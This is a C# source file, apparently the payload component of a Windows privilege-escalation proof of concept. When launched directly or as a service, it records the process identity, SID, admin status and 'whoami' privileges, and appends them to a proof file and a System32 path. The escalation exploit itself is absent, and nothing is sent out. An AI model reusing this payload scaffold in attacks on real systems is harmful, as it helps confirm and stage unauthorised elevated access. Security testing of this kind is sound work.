using System.Diagnostics;
using System.Security.Principal;
using System.ServiceProcess;
using System.Text;

namespace EopPayload;

internal static class Program
{
    private static int Main(string[] args)
    {
        string mode = args.Length > 0 ? args[0] : "run";
        if (mode == "svc")
        {
            string name = args.ElementAtOrDefault(1) ?? "EopEsc416R2Payload";
            string proof = args.ElementAtOrDefault(2) ?? string.Empty;
            string sys32 = args.ElementAtOrDefault(3) ?? string.Empty;
            ServiceBase.Run(new PayloadService(name, proof, sys32));
            return 0;
        }

        WriteProof(args.ElementAtOrDefault(1) ?? string.Empty, args.ElementAtOrDefault(2) ?? string.Empty);
        return 0;
    }

    internal static void WriteProof(string proofPath, string sys32Path)
    {
        var sb = new StringBuilder();
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            string name = wi.Name;
            string sid = wi.User?.Value ?? string.Empty;
            bool isAdminRole = new WindowsPrincipal(wi).IsInRole(WindowsBuiltInRole.Administrator);
            sb.AppendLine("PAYLOAD-MARKER " + DateTime.UtcNow.ToString("O"));
            sb.AppendLine("PAYLOAD_NAME=" + name);
            sb.AppendLine("PAYLOAD_SID=" + sid);
            sb.AppendLine("PAYLOAD_IS_ADMIN_ROLE=" + isAdminRole);
            sb.AppendLine("PAYLOAD_ENV_USER=" + Environment.UserName);
            sb.AppendLine("PAYLOAD_RUNTIME=" + Environment.Version + " RID=" +
                          System.Runtime.InteropServices.RuntimeInformation.RuntimeIdentifier);
            try
            {
                var psi = new ProcessStartInfo("whoami.exe", "/user /priv /groups")
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };
                using var p = Process.Start(psi)!;
                sb.Append(p.StandardOutput.ReadToEnd());
                p.WaitForExit(15000);
            }
            catch (Exception ex)
            {
                sb.AppendLine("WHOAMI_ERR=" + ex.GetType().Name + ": " + ex.Message);
            }
        }
        catch (Exception ex)
        {
            sb.AppendLine("PROOF_ERR=" + ex.GetType().Name + ": " + ex.Message);
        }

        string text = sb.ToString() + "\n";
        try { if (proofPath.Length > 0) File.AppendAllText(proofPath, text); } catch { }
        try { if (sys32Path.Length > 0) File.AppendAllText(sys32Path, text); } catch { }
    }
}

internal sealed class PayloadService : ServiceBase
{
    private readonly string _proofPath;
    private readonly string _sys32Path;

    public PayloadService(string name, string proofPath, string sys32Path)
    {
        ServiceName = name;
        _proofPath = proofPath;
        _sys32Path = sys32Path;
        AutoLog = false;
    }

    protected override void OnStart(string[] args)
    {
        Program.WriteProof(_proofPath, _sys32Path);
    }

    protected override void OnStop() { }
}
